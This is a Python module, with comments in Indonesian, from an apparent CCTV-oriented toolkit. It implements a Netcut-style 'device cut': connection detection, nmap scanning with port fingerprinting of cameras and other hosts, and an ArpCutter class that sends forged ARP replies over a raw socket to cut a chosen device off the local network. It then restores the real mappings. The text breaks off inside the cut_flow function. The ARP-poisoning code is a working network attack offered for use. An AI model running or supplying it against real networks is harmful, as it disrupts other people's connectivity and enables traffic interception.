"""Modul 31: Device Cut (Netcut-style ARP Spoof) — scan, identifikasi, cut, & auto-restore.

Alur utama:
- Deteksi koneksi Wi-Fi dan LAN/Ethernet aktif lengkap (SSID, signal, IP, gateway, MAC, link speed).
- Scan perangkat pada interface terpilih memakai nmap (XML) + fingerprint port umum (CCTV/RTSP, dll).
- ARP spoof murni via raw socket AF_PACKET: target & gateway diberi mapping MAC palsu
  sehingga target kehilangan akses jaringan, lalu ARP asli dikirim ulang saat cut berhenti.
- Cut aktif bisa dihentikan manual (Enter / aksi Restore ARP), otomatis setelah durasi,
  atau otomatis dipulihkan saat aplikasi ditutup.
"""

from __future__ import annotations

import ipaddress
import os
import re
import shutil
import socket
import struct
import subprocess
import threading
import time
import xml.etree.ElementTree as ET
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from typing import Optional

from rich import box
from rich.panel import Panel
from rich.table import Table

from cctvtools.utils.nmap_parser import NmapExecutionError, run_nmap_xml
from cctvtools.utils.network import lookup_oui_vendor
from cctvtools.utils.session import HostRecord, SessionState
from cctvtools.utils.ui import (
    console,
    prompt_text,
    show_error,
    show_module_header,
    show_success,
    show_warning,
)

FINGERPRINT_PORTS = (
    "21,22,23,53,80,81,139,443,445,554,631,1883,3389,8000,8080,8443,"
    "8554,8888,9000,34567,37777"
)

_HOSTNAME_RE = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9\-\.]{0,251}[A-Za-z0-9])?$")


# ────────────────────────────── Data model ──────────────────────────────


@dataclass
class WifiNetwork:
    """Satu jaringan Wi-Fi terdeteksi dari nmcli."""

    ssid: str
    signal_dbm: int
    security: Optional[str] = None
    rate: Optional[str] = None


@dataclass
class LanHost:
    """Satu perangkat LAN hasil scan nmap + fingerprint."""

    ip: str
    mac: str = "unknown"
    hostname: Optional[str] = None
    vendor: Optional[str] = None
    ports: list[int] = field(default_factory=list)
    device: Optional[str] = None


@dataclass
class Connection:
    """Informasi koneksi aktif pada satu interface (Wi-Fi atau LAN/Ethernet)."""

    kind: str  # "wifi" atau "lan"
    iface: str
    ip: str
    cidr: str
    subnet: str
    gateway: Optional[str]
    mac: str
    link_speed: Optional[int] = None
    ssid: Optional[str] = None
    signal_dbm: Optional[int] = None
    security: Optional[str] = None
    rate: Optional[str] = None


@dataclass
class ActiveCut:
    """Cut ARP yang sedang aktif pada satu interface."""

    iface: str
    target_ip: str
    target_mac: str
    gateway_ip: str
    gateway_mac: str
    cutter: "ArpCutter"
    started_at: float
    auto_restore_sec: Optional[float] = None


# ────────────────────────────── System helpers ──────────────────────────────


def _is_root() -> bool:
    geteuid = getattr(os, "geteuid", None)
    return bool(geteuid and geteuid() == 0)


def _run_capture(cmd: list[str], timeout: float = 5) -> Optional[subprocess.CompletedProcess[str]]:
    try:
        return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
        return None


def split_nmcli_line(line: str) -> list[str]:
    """Pecah output nmcli terse (-t) pada titik dua yang tidak di-escape."""
    fields: list[str] = []
    cur: list[str] = []
    i = 0
    while i < len(line):
        ch = line[i]
        if ch == "\\" and i + 1 < len(line):
            cur.append(line[i + 1])
            i += 2
            continue
        if ch == ":":
            fields.append("".join(cur))
            cur = []
            i += 1
            continue
        cur.append(ch)
        i += 1
    fields.append("".join(cur))
    return fields


def _signal_bar(dbm: int) -> str:
    """Bar sinyal 5 blok berwarna dari nilai dBm."""
    pct = max(0, min(100, 2 * (dbm + 100)))
    fill = max(0, min(5, round(pct / 20)))
    bar = "█" * fill + "░" * (5 - fill)
    if dbm >= -60:
        col = "green"
    elif dbm >= -75:
        col = "yellow"
    else:
        col = "red"
    return f"[{col}]{bar}[/{col}]"


# ────────────────────────────── Connection discovery ──────────────────────────────


def _iface_ipv4_cidr(iface: str) -> Optional[str]:
    res = _run_capture(["ip", "-4", "-o", "addr", "show", "dev", iface, "scope", "global"])
    if not res or res.returncode != 0:
        return None
    m = re.search(r"inet (\d+\.\d+\.\d+\.\d+/\d+)", res.stdout)
    return m.group(1) if m else None


def _iface_gateway(iface: str) -> Optional[str]:
    res = _run_capture(["ip", "-4", "route", "show", "default", "dev", iface])
    if not res or res.returncode != 0:
        return None
    for line in res.stdout.splitlines():
        parts = line.split()
        if "via" in parts:
            return parts[parts.index("via") + 1]
    return None


def _iface_link_speed(iface: str) -> Optional[int]:
    try:
        with open(f"/sys/class/net/{iface}/speed") as f:
            val = int(f.read().strip())
            return val if val > 0 else None
    except (OSError, ValueError):
        return None


def _iface_mac(iface: str) -> Optional[str]:
    try:
        with open(f"/sys/class/net/{iface}/address") as f:
            val = f.read().strip().lower()
            return val or None
    except OSError:
        return None


def _device_status() -> list[dict[str, str]]:
    """Entri `nmcli device status`: [{name, type, state}, ...]."""
    res = _run_capture(["nmcli", "-t", "-f", "DEVICE,TYPE,STATE", "device", "status"])
    if not res or res.returncode != 0:
        return []
    devices: list[dict[str, str]] = []
    for line in res.stdout.splitlines():
        parts = split_nmcli_line(line)
        if len(parts) >= 3:
            devices.append({"name": parts[0], "type": parts[1], "state": parts[2]})
    return devices


def _wifi_active_details() -> Optional[dict[str, object]]:
    """SSID/signal/security/rate jaringan Wi-Fi yang sedang aktif."""
    res = _run_capture(
        ["nmcli", "-t", "-f", "ACTIVE,SSID,SIGNAL,SECURITY,RATE", "dev", "wifi", "list"], timeout=8
    )
    if not res or res.returncode != 0:
        return None
    for line in res.stdout.splitlines():
        fields = split_nmcli_line(line)
        if len(fields) >= 5 and fields[0] in ("yes", "*") and fields[1]:
            try:
                quality = int(fields[2])
                dbm = round(quality / 2 - 100) if quality > 0 else quality
            except ValueError:
                dbm = -100
            return {
                "ssid": fields[1],
                "signal_dBm": dbm,
                "security": fields[3] or None,
                "rate": fields[4] or None,
            }
    return None


def _iface_kind(iface: str) -> str:
    """Tebak jenis interface: 'wifi' bila wireless, selain itu 'lan'."""
    if os.path.isdir(f"/sys/class/net/{iface}/wireless"):
        return "wifi"
    for dev in _device_status():
        if dev["name"] == iface:
            return "wifi" if dev["type"] in ("wifi", "wireless") else "lan"
    return "lan"


def build_connection(kind: str, iface: str) -> Optional[Connection]:
    """Bangun Connection dari interface tertentu; None bila tidak ada IPv4 global."""
    cidr = _iface_ipv4_cidr(iface)
    if not cidr:
        return None
    ip = cidr.split("/", 1)[0]
    try:
        subnet = str(ipaddress.ip_interface(cidr).network)
    except ValueError:
        return None
    conn = Connection(
        kind=kind,
        iface=iface,
        ip=ip,
        cidr=cidr,
        subnet=subnet,
        gateway=_iface_gateway(iface),
        mac=_iface_mac(iface) or "unknown",
        link_speed=_iface_link_speed(iface),
    )
    if kind == "wifi":
        details = _wifi_active_details()
        if details:
            conn.ssid = str(details["ssid"]) if details.get("ssid") else None
            signal = details.get("signal_dBm")
            conn.signal_dbm = int(signal) if isinstance(signal, int) else None
            conn.security = str(details["security"]) if details.get("security") else None
            conn.rate = str(details["rate"]) if details.get("rate") else None
    return conn


def connection_for_interface(iface: str) -> Optional[Connection]:
    """Connection untuk interface tertentu (dipakai GUI / --cut-iface)."""
    return build_connection(_iface_kind(iface), iface)


def _route_info() -> tuple[Optional[str], Optional[str], Optional[str]]:
    """(iface, local_ip, gateway_ip) dari rute default IPv4."""
    iface = local_ip = gateway_ip = None
    res = _run_capture(["ip", "-4", "route", "get", "1.1.1.1"])
    if res and res.returncode == 0:
        parts = res.stdout.split()
        if "dev" in parts:
            iface = parts[parts.index("dev") + 1]
        if "src" in parts:
            local_ip = parts[parts.index("src") + 1]
    res = _run_capture(["ip", "-4", "route", "show", "default"])
    if res and res.returncode == 0:
        for line in res.stdout.splitlines():
            parts = line.split()
            if "via" in parts:
                gateway_ip = parts[parts.index("via") + 1]
                if iface is None and "dev" in parts:
                    iface = parts[parts.index("dev") + 1]
                break
    return iface, local_ip, gateway_ip


def default_connection() -> Optional[Connection]:
    """Connection pada interface rute default (fallback ke koneksi Wi-Fi/LAN pertama)."""
    iface, _, _ = _route_info()
    if iface:
        conn = connection_for_interface(iface)
        if conn:
            return conn
    conns = get_connections()
    return conns.get("wifi") or conns.get("lan")


def get_connections() -> dict[str, Optional[Connection]]:
    """Deteksi koneksi Wi-Fi dan LAN/Ethernet yang sedang tersambung."""
    wifi: Optional[Connection] = None
    lan: Optional[Connection] = None
    for dev in _device_status():
        if not dev["state"].startswith("connected"):
            continue
        if dev["type"] == "wifi" and wifi is None:
            wifi = build_connection("wifi", dev["name"])
        elif dev["type"] == "ethernet" and lan is None:
            lan = build_connection("lan", dev["name"])
    return {"wifi": wifi, "lan": lan}


# ────────────────────────────── Discovery & fingerprint ──────────────────────────────


def scan_wifi_networks() -> list[WifiNetwork]:
    """Daftar jaringan Wi-Fi sekitar via nmcli (rescan, fallback cache)."""
    res = _run_capture(
        ["nmcli", "-t", "-f", "SSID,SIGNAL,SECURITY,RATE", "dev", "wifi", "list", "--rescan", "yes"],
        timeout=20,
    )
    if not res or res.returncode != 0:
        res = _run_capture(
            ["nmcli", "-t", "-f", "SSID,SIGNAL,SECURITY,RATE", "dev", "wifi", "list"], timeout=20
        )
    if not res or res.returncode != 0:
        return []
    networks: list[WifiNetwork] = []
    seen: set[str] = set()
    for line in res.stdout.splitlines():
        fields = split_nmcli_line(line)
        if len(fields) < 4:
            continue
        ssid, signal_str, security, rate = fields[0], fields[1], fields[2], fields[3]
        if not ssid or ssid in seen:
            continue
        seen.add(ssid)
        try:
            quality = int(signal_str)
            dbm = round(quality / 2 - 100) if quality > 0 else quality
        except ValueError:
            dbm = -100
        networks.append(
            WifiNetwork(
                ssid=ssid,
                signal_dbm=dbm,
                security=security or None,
                rate=rate or None,
            )
        )
    return sorted(networks, key=lambda n: n.signal_dbm, reverse=True)


def parse_ping_xml(root: ET.Element) -> list[LanHost]:
    """Ekstrak host UP (IP, MAC, hostname, vendor) dari XML `nmap -sn`."""
    hosts: list[LanHost] = []
    for host in root.findall("host"):
        status = host.find("status")
        if status is None or status.get("state") != "up":
            continue
        ip: Optional[str] = None
        mac: Optional[str] = None
        vendor: Optional[str] = None
        for addr in host.findall("address"):
            atype = addr.get("addrtype")
            if atype == "ipv4":
                ip = addr.get("addr")
            elif atype == "mac":
                mac = addr.get("addr")
                vendor = addr.get("vendor")
        if not ip:
            continue
        hostname: Optional[str] = None
        for hn in host.findall("hostnames/hostname"):
            if hn.get("name"):
                hostname = hn.get("name")
                break
        hosts.append(
            LanHost(
                ip=ip,
                mac=(mac or "unknown").lower(),
                hostname=hostname,
                vendor=vendor or None,
            )
        )
    return hosts


def parse_ports_xml(root: ET.Element) -> dict[str, list[int]]:
    """Ekstrak port TCP terbuka per IP dari XML nmap."""
    out: dict[str, list[int]] = {}
    for host in root.findall("host"):
        ip: Optional[str] = None
        for addr in host.findall("address"):
            if addr.get("addrtype") == "ipv4":
                ip = addr.get("addr")
        if not ip:
            continue
        ports: list[int] = []
        for port in host.findall("ports/port"):
            state = port.find("state")
            if state is not None and state.get("state") == "open":
                try:
                    ports.append(int(port.get("portid") or "0"))
                except (TypeError, ValueError):
                    pass
        out[ip] = sorted(p for p in ports if p)
    return out


def nmap_ping_scan(subnet: str) -> Optional[list[LanHost]]:
    """Ping scan nmap; None bila nmap tidak tersedia/gagal (pemanggil fallback)."""
    if shutil.which("nmap") is None:
        return None
    try:
        root = run_nmap_xml(
            ["-sn", "-T4", subnet],
            status_text=f"Scan nmap {subnet}...",
            show_spinner=False,
        )
    except NmapExecutionError:
        return None
    return parse_ping_xml(root)


def nmap_fingerprint_ports(ips: list[str]) -> dict[str, list[int]]:
    """Scan port umum (terbuka) pada host hidup untuk menebak tipe perangkat."""
    if not ips or shutil.which("nmap") is None:
        return {}
    args = ["-n", "-Pn", "-T4", "--open", "-p", FINGERPRINT_PORTS, "-sS" if _is_root() else "-sT", *ips]
    try:
        root = run_nmap_xml(args, show_spinner=False)
    except NmapExecutionError:
        return {}
    return parse_ports_xml(root)


def guess_device(host: LanHost) -> str:
    """Tebak tipe perangkat dari port terbuka, vendor, dan hostname."""
    vendor = (host.vendor or "").lower()
    hostname = (host.hostname or "").lower()
    ports = set(host.ports)
    text = vendor + " " + hostname

    cctv_vendors = (
        "hikvision", "dahua", "axis", "reolink", "amcrest", "uniview", "xiongmai",
        "cctv", "ipcam", "foscam", "ezviz", "imou", "tvt", "jovision",
    )
    if any(k in text for k in cctv_vendors) or ports & {554, 8554, 37777, 34567}:
        tag = "CCTV/DVR"
        if ports & {554, 8554}:
            tag += " (RTSP)"
        return tag

    hints: list[str] = []
    if ports & {445, 139}:
        hints.append("Windows/SMB")
    if 22 in ports:
        hints.append("SSH")
    if 23 in ports:
        hints.append("Telnet")
    if 631 in ports:
        hints.append("Printer")
    if 3389 in ports:
        hints.append("RDP")
    if 1883 in ports:
        hints.append("MQTT/IoT")
    if ports & {80, 443, 8000, 8080, 81, 8888, 8443}:
        hints.append("Web")
    if hints:
        label = ", ".join(hints)
        if host.ports:
            label += " (" + ",".join(str(p) for p in host.ports[:6]) + ")"
        return label

    if any(k in text for k in ("xiaomi", "samsung", "apple", "oppo", "vivo", "huawei", "motorola", "realme", "oneplus", "iphone", "android")):
        return "Phone/tablet"
    if any(k in text for k in ("tp-link", "tp link", "ubiquiti", "cisco", "mikrotik", "router", "openwrt", "dlink", "d-link", "zyxel", "tenda")):
        return "Router/AP"
    if any(k in text for k in ("intel", "realtek", "liteon", "dell", "lenovo", "hp inc", "asus", "acer", "msi", "gigabyte", "micro-star")):
        return "PC/laptop"
    return "Unknown"


def _ping_once(ip: str, timeout: int = 2, iface: Optional[str] = None) -> bool:
    cmd = ["ping", "-c", "1", "-W", str(timeout)]
    if iface:
        cmd += ["-I", iface]
    cmd.append(ip)
    try:
        res = subprocess.run(cmd, capture_output=True, text=True, timeout=max(2, timeout + 2))
        return res.returncode == 0
    except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
        return False


def _get_mac(ip: str, iface: Optional[str] = None) -> str:
    """MAC dari tabel neighbour (`ip neigh`, opsional dibatasi ke dev iface); 'unknown' bila belum ada."""
    cmd = ["ip", "neigh", "show", ip]
    if iface:
        cmd += ["dev", iface]
    res = _run_capture(cmd)
    if not res or res.returncode != 0:
        return "unknown"
    for line in res.stdout.splitlines():
        tokens = line.split()
        if "lladdr" in tokens:
            idx = tokens.index("lladdr")
            if idx + 1 < len(tokens):
                return tokens[idx + 1].lower()
    return "unknown"


def _get_hostname(ip: str) -> Optional[str]:
    try:
        name = socket.gethostbyaddr(ip)[0]
    except (socket.herror, socket.gaierror, OSError):
        return None
    if not name or name == ip:
        return None
    if not _HOSTNAME_RE.match(name):
        return None
    return name


def _enrich_host(ip: str, iface: Optional[str] = None) -> LanHost:
    host = LanHost(ip=ip, mac=_get_mac(ip, iface), hostname=_get_hostname(ip))
    host.vendor = lookup_oui_vendor(host.mac) or None
    host.device = guess_device(host)
    return host


def _ping_sweep(
    subnet: str, local_ip: Optional[str], timeout: int = 2, iface: Optional[str] = None
) -> list[LanHost]:
    """Fallback ping paralel bila nmap tidak tersedia."""
    net = ipaddress.IPv4Network(subnet, strict=False)
    targets = [str(ip) for ip in net.hosts() if str(ip) != local_ip]
    if not targets:
        return []
    try:
        with ThreadPoolExecutor(max_workers=64) as pool:
            alive = [
                addr for addr, ok in pool.map(lambda a: (a, _ping_once(a, timeout, iface)), targets) if ok
            ]
            return list(pool.map(lambda a: _enrich_host(a, iface), alive))
    except Exception:
        return [_enrich_host(a, iface) for a in targets if _ping_once(a, timeout, iface)]


def resolve_host_mac(ip: str, iface: Optional[str] = None) -> Optional[str]:
    """Resolve MAC host via tabel neigh (ping singkat untuk memicu ARP di iface)."""
    mac = _get_mac(ip, iface)
    if mac != "unknown":
        return mac
    for _ in range(3):
        _ping_once(ip, 1, iface)
        time.sleep(0.2)
        mac = _get_mac(ip, iface)
        if mac != "unknown":
            return mac
    return None


def scan_hosts(
    iface: Optional[str] = None,
    subnet: Optional[str] = None,
    local_ip: Optional[str] = None,
    fingerprint: bool = True,
) -> list[LanHost]:
    """Scan perangkat LAN pada subnet interface dengan nmap + fingerprint port.

    Fallback ke ping sweep paralel bila nmap tidak tersedia. Host sendiri dibuang.
    """
    if iface:
        cidr = _iface_ipv4_cidr(iface)
        if cidr:
            local_ip = local_ip or cidr.split("/", 1)[0]
            if subnet is None:
                try:
                    subnet = str(ipaddress.ip_interface(cidr).network)
                except ValueError:
                    subnet = None
    if subnet is None:
        route_iface, route_ip, _ = _route_info()
        local_ip = local_ip or route_ip
        if not local_ip:
            local_ip = socket.gethostbyname(socket.gethostname())
        subnet = local_ip.rsplit(".", 1)[0] + ".0/24"
        if iface is None:
            iface = route_iface

    hosts = nmap_ping_scan(subnet)
    if hosts is None:
        hosts = _ping_sweep(subnet, local_ip, iface=iface)
    else:
        if hosts and fingerprint:
            port_map = nmap_fingerprint_ports([h.ip for h in hosts])
            for h in hosts:
                h.ports = port_map.get(h.ip, [])
        for h in hosts:
            if not h.vendor:
                h.vendor = lookup_oui_vendor(h.mac) or None
            h.device = guess_device(h)
    if local_ip:
        hosts = [h for h in hosts if h.ip != local_ip]
    return sorted(hosts, key=_ip_sort_key)


def _ip_sort_key(host: LanHost) -> tuple[int, ...]:
    try:
        return tuple(int(p) for p in host.ip.split("."))
    except ValueError:
        return (0,)


def _is_ipv4(text: str) -> bool:
    try:
        ipaddress.IPv4Address(text.strip())
        return True
    except ValueError:
        return False


def match_hosts(hosts: list[LanHost], query: str) -> list[LanHost]:
    """Cari host berdasarkan IP/MAC persis atau substring hostname/vendor/device/IP/nomor."""
    q = query.strip().lower()
    if q.startswith("cut "):
        q = q[4:].strip()
    if not q:
        return []
    exact = [h for h in hosts if h.ip.lower() == q or h.mac.lower() == q]
    if exact:
        return exact
    if q.isdigit():
        idx = int(q)
        if 1 <= idx <= len(hosts):
            return [hosts[idx - 1]]
    return [
        h
        for h in hosts
        if q in h.ip.lower()
        or q in (h.hostname or "").lower()
        or q in (h.vendor or "").lower()
        or q in (h.device or "").lower()
    ]


def resolve_target(hosts: list[LanHost], query: str) -> tuple[Optional[LanHost], Optional[str]]:
    """Ubah input pengguna (nomor/nama/vendor/IP/`cut <target>`) menjadi satu LanHost."""
    raw = query.strip()
    low = raw.lower()
    q = raw[4:].strip() if low.startswith("cut ") else raw
    if not q:
        return None, "Target kosong."
    if q.isdigit():
        idx = int(q)
        if hosts and 1 <= idx <= len(hosts):
            return hosts[idx - 1], None
        return None, f"Nomor {idx} di luar daftar (1–{len(hosts)})." if hosts else "Daftar perangkat kosong."
    matches = match_hosts(hosts, q)
    if len(matches) == 1:
        return matches[0], None
    if len(matches) > 1:
        listing = ", ".join(f"{m.ip} ({m.device or m.vendor or m.mac})" for m in matches[:8])
        return None, f"{len(matches)} perangkat cocok dengan '{q}': {listing}. Gunakan IP/nama lebih spesifik."
    if _is_ipv4(q):
        return LanHost(ip=q, mac="unknown"), None
    return None, f"Tidak ada perangkat yang cocok dengan '{q}'."


# ────────────────────────────── ARP cutter ──────────────────────────────


def _mac_bytes(mac: str) -> bytes:
    return bytes(int(x, 16) for x in mac.split(":"))


def build_arp_frame(
    ether_dst: str,
    ether_src: str,
    op: int,
    sha: str,
    spa: str,
    tha: str,
    tpa: str,
) -> bytes:
    """Bangun frame Ethernet + ARP (op 1=request, 2=reply)."""
    eth = _mac_bytes(ether_dst) + _mac_bytes(ether_src) + struct.pack("!H", 0x0806)
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, op)
    arp += _mac_bytes(sha) + socket.inet_aton(spa)
    arp += _mac_bytes(tha) + socket.inet_aton(tpa)
    return eth + arp


class ArpCutter:
    """ARP spoofer Netcut-style: racuni mapping target<->gateway, pulihkan saat stop."""

    def __init__(
        self,
        iface: str,
        local_mac: str,
        target_ip: str,
        target_mac: str,
        gateway_ip: str,
        gateway_mac: str,
        interval: float = 1.0,
    ) -> None:
        self.iface = iface
        self.local_mac = local_mac.lower()
        self.target_ip = target_ip
        self.target_mac = target_mac.lower()
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac.lower()
        self.interval = interval
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self._sock: Optional[socket.socket] = None

    def _open(self) -> None:
        if not hasattr(socket, "AF_PACKET"):
            raise OSError("Raw socket AF_PACKET hanya tersedia di Linux.")
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
        try:
            sock.bind((self.iface, 0))
        except OSError:
            sock.close()
            raise
        self._sock = sock

    def _poison_packets(self) -> tuple[bytes, bytes]:
        # Ke target: "IP gateway ada di MAC laptop ini"
        to_target = build_arp_frame(
            self.target_mac, self.local_mac, 2, self.local_mac, self.gateway_ip, self.target_mac, self.target_ip
        )
        # Ke gateway: "IP target ada di MAC laptop ini"
        to_gateway = build_arp_frame(
            self.gateway_mac, self.local_mac, 2, self.local_mac, self.target_ip, self.gateway_mac, self.gateway_ip
        )
        return to_target, to_gateway

    def _restore_packets(self) -> tuple[bytes, bytes]:
        # Kembalikan mapping asli ke target dan gateway
        to_target = build_arp_frame(
            self.target_mac, self.gateway_mac, 2, self.gateway_mac, self.gateway_ip, self.target_mac, self.target_ip
        )
        to_gateway = build_arp_frame(
            self.gateway_mac, self.target_mac, 2, self.target_mac, self.target_ip, self.gateway_mac, self.gateway_ip
        )
        return to_target, to_gateway

    def _run(self) -> None:
        while not self._stop.is_set():
            sock = self._sock
            if sock is None:
                break
            for pkt in self._poison_packets():
                try:
                    sock.send(pkt)
                except OSError:
                    pass
            self._stop.wait(self.interval)

    def start(self) -> None:
        self._open()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=2)
            self._thread = None
        if self._sock is None:
            return
        try:
            for pkt in self._restore_packets():
                for _ in range(5):
                    try:
                        self._sock.send(pkt)
                    except OSError:
                        break
        finally:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None


_CUT_LOCK = threading.Lock()
_ACTIVE_CUTS: dict[str, ActiveCut] = {}


def active_cuts() -> list[ActiveCut]:
    """Daftar cut ARP yang sedang aktif (salinan aman untuk dibaca)."""
    with _CUT_LOCK:
        return list(_ACTIVE_CUTS.values())


def has_active_cut() -> bool:
    with _CUT_LOCK:
        return bool(_ACTIVE_CUTS)


def stop_cut(iface: Optional[str] = None, token: Optional[ArpCutter] = None) -> list[str]:
    """Hentikan cut aktif (semua / satu interface / satu cutter) dan pulihkan ARP.

    Mengembalikan daftar catatan pemulihan untuk ditampilkan.
    """
    with _CUT_LOCK:
        if token is not None:
            keys = [k for k, c in _ACTIVE_CUTS.items() if c.cutter is token]
        elif iface is not None:
            keys = [iface] if iface in _ACTIVE_CUTS else []
        else:
            keys = list(_ACTIVE_CUTS.keys())
        removed = [(k, _ACTIVE_CUTS.pop(k)) for k in keys]
    notes: list[str] = []
    for key, cut in removed:
        try:
            cut.cutter.stop()
        except Exception as exc:  # noqa: BLE001 - pemulihan harus tetap dilaporkan
            notes.append(f"ARP {cut.target_ip} ({key}): gagal stop ({exc})")
        else:
            notes.append(f"ARP dipulihkan untuk {cut.target_ip} ({key}).")
    return notes


def start_cut(
    target_ip: str,
    iface: str,
    gateway_ip: Optional[str] = None,
    target_mac: Optional[str] = None,
    local_ip: Optional[str] = None,
    auto_restore_sec: Optional[float] = None,
) -> tuple[Optional[ArpCutter], str]:
    """Mulai ARP cut (non-blocking). Kembalikan (ArpCutter|None, pesan_error)."""
    if not _is_root():
        return None, "Cut membutuhkan hak akses root (jalankan via sudo)."
    if not hasattr(socket, "AF_PACKET"):
        return None, "ARP cut dengan raw socket hanya didukung di Linux."

    cidr = _iface_ipv4_cidr(iface)
    local_ip = cidr.split("/", 1)[0] if cidr else local_ip
    if gateway_ip is None:
        gateway_ip = _iface_gateway(iface)
    if not local_ip or not gateway_ip:
        return None, f"Interface {iface} tidak memiliki IPv4/gateway default; ARP cut butuh gateway di interface ini."

    local_mac = _iface_mac(iface)
    if not local_mac:
        return None, f"MAC interface {iface} tidak dapat dibaca."
    gateway_mac = resolve_host_mac(gateway_ip, iface)
    if not gateway_mac:
        return None, f"MAC gateway {gateway_ip} tidak dapat di-resolve."

    target_ip = target_ip.strip()
    if not _is_ipv4(target_ip):
        return None, f"IP target tidak valid: {target_ip}"
    if target_mac in (None, "", "unknown"):
        target_mac = resolve_host_mac(target_ip, iface)
    if not target_mac:
        return None, f"Target {target_ip} tidak ditemukan di LAN (MAC tidak ada di tabel ARP)."
    target_mac = target_mac.lower()
    if target_ip == local_ip or target_mac == local_mac.lower():
        return None, "Target adalah perangkat ini sendiri. Menolak cut koneksi sendiri."
    if target_ip == gateway_ip or target_mac == gateway_mac.lower():
        return None, "Menolak cut gateway (akan memutus koneksi perangkat ini juga)."

    # Satu cut aktif per interface: cut sebelumnya dipulihkan dulu.
    stop_cut(iface)

    cutter = ArpCutter(iface, local_mac, target_ip, target_mac, gateway_ip, gateway_mac)
    try:
        cutter.start()
    except OSError as exc:
        return None, f"Gagal memulai ARP spoofing di {iface}: {exc}"

    cut = ActiveCut(
        iface=iface,
        target_ip=target_ip,
        target_mac=target_mac,
        gateway_ip=gateway_ip,
        gateway_mac=gateway_mac,
        cutter=cutter,
        started_at=time.time(),
        auto_restore_sec=auto_restore_sec if (auto_restore_sec and auto_restore_sec > 0) else None,
    )
    with _CUT_LOCK:
        _ACTIVE_CUTS[iface] = cut
    if cut.auto_restore_sec:
        timer = threading.Timer(cut.auto_restore_sec, lambda: stop_cut(token=cutter))
        timer.daemon = True
        timer.start()
    return cutter, ""


# ────────────────────────────── Terminal UI (CLI) ──────────────────────────────


def _print_host_table(hosts: list[LanHost]) -> None:
    if not hosts:
        show_warning("Tidak ada perangkat ditemukan pada subnet ini.", title="Scan LAN")
        return
    table = Table(title=f"Perangkat LAN ({len(hosts)})", box=box.ROUNDED, border_style="cyan")
    table.add_column("#", justify="right", style="bold cyan")
    table.add_column("IP", style="bold")
    table.add_column("MAC")
    table.add_column("Host")
    table.add_column("Vendor")
    table.add_column("Perangkat", style="yellow")
    table.add_column("Port", style="dim")
    for i, h in enumerate(hosts, 1):
        table.add_row(
            str(i),
            h.ip,
            h.mac,
            h.hostname or "-",
            h.vendor or "-",
            h.device or "-",
            ",".join(str(p) for p in h.ports) or "-",
        )
    console.print(table)


def _connection_panel(conn: Optional[Connection], kind: str) -> Panel:
    if kind == "wifi":
        title = "Wi-Fi"
        border = "cyan"
    else:
        title = "LAN / Ethernet"
        border = "green"

    if conn is None:
        return Panel("[dim]Status: Not connected[/dim]", title=title, border_style="grey50", box=box.ROUNDED)

    lines = ["[green bold]Status: Connected[/green bold]"]
    if kind == "wifi":
        lines.append(f"[dim]SSID:[/dim] [bold]{conn.ssid or '-'}[/bold]")
        if conn.signal_dbm is not None:
            lines.append(f"[dim]Signal:[/dim] {_signal_bar(conn.signal_dbm)} {conn.signal_dbm:4d} dBm")
        lines.append(
            f"[dim]Security:[/dim] {conn.security or 'Open'}      [dim]Speed:[/dim] {conn.rate or 'N/A'}"
        )
    else:
        speed = f"{conn.link_speed} Mb/s" if conn.link_speed else "N/A"
        lines.append(f"[dim]Link speed:[/dim] {speed}")
    lines.append(f"[dim]Interface:[/dim] {conn.iface}      [dim]MAC:[/dim] {conn.mac}")
    lines.append(f"[dim]IP:[/dim] {conn.cidr}      [dim]Gateway:[/dim] {conn.gateway or 'N/A'}")
    lines.append(f"[dim]Subnet:[/dim] {conn.subnet}")
    return Panel("\n".join(lines), title=title, border_style=border, box=box.ROUNDED)


def _render_connections_screen(conns: dict[str, Optional[Connection]]) -> None:
    wifi_conn = conns.get("wifi")
    lan_conn = conns.get("lan")
    console.print(_connection_panel(wifi_conn, "wifi"))
    console.print(_connection_panel(lan_conn, "lan"))
    wifi_label = f"{wifi_conn.iface} · {wifi_conn.ssid or 'connected'}" if wifi_conn else "not connected"
    lan_label = f"{lan_conn.iface} · {lan_conn.cidr}" if lan_conn else "not connected"
    menu = Table(box=box.ROUNDED, show_header=False, border_style="blue", title="Scan & Cut — pilih koneksi")
    menu.add_column("Opsi", style="bold cyan", no_wrap=True)
    menu.add_column("Keterangan")
    menu.add_row("[1] Wi-Fi", wifi_label if wifi_conn else f"[dim]{wifi_label}[/dim]")
    menu.add_row("[2] LAN", lan_label if lan_conn else f"[dim]{lan_label}[/dim]")
    menu.add_row("[r]", "Refresh status")
    menu.add_row("[q]", "Keluar")
    console.print(menu)


def _host_to_record(host: LanHost) -> HostRecord:
    is_cctv = "CCTV" in (host.device or "") or bool(set(host.ports) & {554, 8554, 37777, 34567})
    hint_parts = [host.device or "-"]
    if host.ports:
        hint_parts.append("port " + ",".join(str(p) for p in host.ports[:8]))
    return HostRecord(
        ip=host.ip,
        mac=host.mac if host.mac != "unknown" else "",
        hostname=host.hostname or "",
        vendor=host.vendor or "",
        is_cctv=is_cctv,
        device_hint=" · ".join(hint_parts),
        source="device_cut",
    )


def cut_flow(
    conn: Connection,
    host: LanHost,
    duration: Optional[float] = None,
    session: Optional[SessionState] = None,
) -> bool:
    """Mulai cut, tunggu Enter/durasi/Ctrl+C, lalu pulihkan ARP. Blokir selama cut."""
    cutter, err = start_cut(
        host.ip,
        conn.iface,
        gateway_ip=conn.gateway,
        target_mac=host.mac if host.mac != "unknown" else None,
        local_ip=conn.ip,
    )
    if cutter is None:
        show_error(err, title="Gagal Memulai Cut")
        return False

    with _CUT_LOCK:
        cut = _ACTIVE_CUTS.get(conn.iface)
    target_mac = cut.target_mac if cut else host.mac
    gateway_ip = cut.gateway_ip if cut else (conn.gateway or "-")
    gateway_mac = cut.gateway_mac if cut else "-"

    console.print(
        Panel(
